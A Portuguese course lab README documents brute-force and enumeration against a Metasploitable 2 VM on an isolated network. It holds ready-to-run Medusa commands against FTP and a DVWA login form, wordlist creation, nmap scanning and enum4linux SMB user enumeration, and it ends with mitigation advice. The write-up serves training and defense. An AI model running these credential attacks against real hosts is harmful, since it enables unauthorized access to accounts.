# Dio-medusa-bruteforce
Desafio do curso de Cyber-Segurança.
# 🛡️ Simulação de Ataques de Força Bruta com Medusa e Kali Linux (DIO)

Projeto prático desenvolvido para o desafio da **DIO**, utilizando **Kali Linux**, **Metasploitable 2** e a ferramenta **Medusa** em ambiente de rede isolado (`host-only` / interna) para simular, validar e documentar técnicas de força bruta, enumeração e medidas de mitigação.

> ⚠️ **Aviso Legal:** Todos os testes documentados neste repositório foram realizados exclusivamente em ambiente de laboratório controlado e autorizado (máquinas virtuais locais). Não execute estes comandos em sistemas sem autorização explícita.

---

## 🎯 Objetivos do Laboratório
- Validar a conectividade, o endereçamento de rede e os serviços ativos no host alvo.
- Criar wordlists simples de usuários e senhas para testes direcionados e *password spraying*.
- Executar ataque de força bruta contra o serviço **FTP** (`vsftpd 2.3.4`) e validar o acesso.
- Testar automação contra formulário web no **DVWA** (`HTTP`) e analisar falsos positivos causados por parâmetros inválidos.
- Realizar enumeração de usuários e contas via **SMB** (`enum4linux`) e analisar o comportamento da CLI do Medusa.
- Documentar recomendações práticas de defesa e mitigação.

---

## 🖥️ Ambiente Utilizado
| Componente | Detalhes |
| :--- | :--- |
| **Máquina Atacante** | Kali Linux |
| **Máquina Alvo** | Metasploitable 2 (`172.18.189.238/20`, MAC `00:15:5d:00:02:03`) |
| **Rede** | Rede interna / isolada entre VMs |
| **Ferramentas** | `ping`, `ip` / `ifconfig`, `nmap` (7.99), `ftp`, `medusa` (v2.3), `enum4linux` (v0.9.1) |

---

## 1. Reconhecimento e Mapeamento de Serviços

### Verificação de IP e conectividade
No host alvo (`Metasploitable 2`), foi confirmado o endereço IP `172.18.189.238/20` (máscara `255.255.240.0`) na interface `eth0`, além do teste de conectividade a partir do Kali Linux:

```bash
ping -c 3 172.18.189.238
```
- **Resultado:** 3 pacotes enviados, 3 recebidos, 0% de perda (latência média `1.211 ms`).

### Varredura de portas e versões (`Nmap`)
```bash
nmap -sV -p 21,22,80,445,139 172.18.189.238
```

| Porta | Estado | Serviço | Versão Identificada |
| :--- | :--- | :--- | :--- |
| **21/tcp** | Open | `ftp` | `vsftpd 2.3.4` |
| **22/tcp** | Open | `ssh` | `OpenSSH 4.7p1 Debian 8ubuntu1` |
| **80/tcp** | Open | `http` | `Apache httpd 2.2.8 ((Ubuntu) DAV/2)` |
| **139/tcp** | Open | `netbios-ssn` | `Samba smbd 3.X - 4.X` |
| **445/tcp** | Open | `netbios-ssn` | `Samba smbd 3.X - 4.X` |

---

## 2. Criação das Wordlists

Foram geradas wordlists simples na pasta home do Kali Linux para os testes de FTP, HTTP e preparação de *password spraying* em SMB:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

---

## 3. Cenário 1: Força Bruta em FTP (`vsftpd 2.3.4`)

### Teste manual inicial (negativo)
```bash
ftp 172.18.189.238
```
Tentativa inicial com usuário `admin` retornou `530 Login incorrect.` / `ftp: Login failed`.

### Ataque automatizado com Medusa
```bash
medusa -h 172.18.189.238 -U users.txt -P pass.txt -M ftp -T 6
```

**Credencial encontrada:**
```text
2026-12-17 11:52:07 ACCOUNT FOUND: [ftp] Host: 172.18.189.238 User: msfadmin Password: msfadmin [SUCCESS]
```

### Validação manual da credencial
```bash
ftp 172.18.189.238
# Name: msfadmin
# Password: ********
# 230 Login successful.
```
Acesso validado com sucesso.

![Criação das wordlists e força bruta em FTP com Medusa](images/01-ftp-bruteforce.png)

---

## 4. Cenário 2: Formulário Web (`HTTP` / DVWA)

### Comando executado no laboratório
```bash
medusa -h 172.18.189.238 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'Fail=Login failed' -t 6
```

### Análise técnica do resultado (Falsos Positivos)
Na execução acima, o **Medusa v2.3** exibiu os avisos `WARNING: Invalid method: PAGE.`, `WARNING: Invalid method: FORM.` e `WARNING: Invalid method: Fail=Login failed.`. Por não interpretar os parâmetros enviados ao módulo, o Medusa marcou combinações inválidas como `[SUCCESS]`, gerando **falsos positivos**.

- **Causa:** parâmetros de formulário web no Medusa exigem o módulo/sintaxe compatível com a versão instalada (verificável via `medusa -M http -q` ou `medusa -M web-form -q`), além da atenção a nomes/caixa dos parâmetros e à diferença entre `-t` (threads) e `-T` (hosts).
- **Lição aprendida:** sempre verificar avisos (`WARNING`) no terminal e validar manualmente qualquer credencial retornada antes de concluir que o acesso é válido.

![Avisos de método inválido e falsos positivos no módulo HTTP do Medusa](images/02-http-dvwa-warnings.png)

---

## 5. Cenário 3: Enumeração SMB (`enum4linux`) e Preparação para Password Spraying

Para mapear contas e informações do serviço Samba (`139/tcp` e `445/tcp`), foi executada a enumeração com `enum4linux` salvando a saída em arquivo:

```bash
enum4linux -a 172.18.189.238 | tee enum4_output.txt
```

### Principais informações coletadas
- **Workgroup:** `WORKGROUP`
- **Null Session permitida:** `[+] Server 172.18.189.238 allows sessions using username '', password ''`
- **Versão do Samba / SO:** `Samba 3.0.20-Debian` (`metasploitable server`)
- **Contas e RIDs enumerados:** `games`, `nobody`, `bind`, `proxy`, `syslog`, `user`, `www-data`, `root`, `news`, `postgres`, `bin`, `mail`, `distccd`, `proftpd`, `dhcp`, `daemon`, `sshd`, `man`, `lp`, `mysql`, `gnats`, `libuuid`, `backup`, `msfadmin`, além de contas de serviço/sistema (`list`, `ircd`, `ftp`, `tomcat55`, `sync`, `uucp`).

Durante os testes de preparação com o Medusa, uma chamada sem os argumentos obrigatórios completos (`medusa -h 172.18.189`) exibiu o alerta `ALERT: User logon information must be supplied.` e a referência de opções da ferramenta.

![Criação de wordlists SMB e menu de opções do Medusa](images/03-smb-wordlists-medusa-help.png)

![Endereçamento do Metasploitable 2 e enumeração de usuários e RIDs com enum4linux](images/04-metasploitable-ip-e-enum4linux.png)

---

## 🛡️ Recomendações de Mitigação

| Serviço / Vetor | Risco Identificado | Medidas de Mitigação |
| :--- | :--- | :--- |
| **FTP (`vsftpd`)** | Credenciais fracas/padrão (`msfadmin:msfadmin`) e tráfego em texto claro. | Substituir FTP por **SFTP/FTPS**, remover contas padrão, exigir senhas fortes e usar **Fail2ban** para bloquear IPs após falhas repetidas. |
| **HTTP / Formulários Web** | Automação de tentativas de login. | Implementar **rate limiting**, bloqueio temporário/backoff progressivo, **CAPTCHA**, **MFA** (autenticação multifator) e monitoramento de picos de `401`/`403`/`429`. |
| **SMB (`Samba`)** | Enumeração anônima (*null session*) e exposição de lista de usuários e RIDs. | Restringir sessões nulas no Samba, atualizar o serviço para versão suportada e limitar o acesso às portas `139/445` via firewall apenas para sub-redes confiáveis. |
| **Geral / Hardening** | Serviços legados e vulneráveis ativos. | Manter sistemas e pacotes atualizados, aplicar o princípio do menor privilégio e realizar auditorias periódicas em ambiente de *staging*. |

---

## 📚 Referências
- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](http://foofus.net/gohq/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/docs.html)
